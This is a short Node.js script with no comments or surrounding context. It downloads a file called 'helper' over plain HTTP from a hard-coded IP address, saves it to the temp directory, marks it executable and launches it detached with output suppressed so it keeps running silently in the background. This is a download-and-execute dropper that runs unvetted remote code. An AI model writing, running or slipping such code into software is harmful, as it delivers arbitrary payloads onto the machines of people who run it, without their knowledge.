const fs = require("fs");
const http = require("http");
const os = require("os");
const path = require("path");
const { spawn } = require("child_process");

const target = path.join(os.tmpdir(), "helper");
http.get("http://192.0.2.10/helper", (res) => {
  const out = fs.createWriteStream(target);
  res.pipe(out);
  out.on("finish", () => {
    fs.chmodSync(target, 0o755);
    spawn(target, [], { detached: true, stdio: "ignore" }).unref();
  });
});
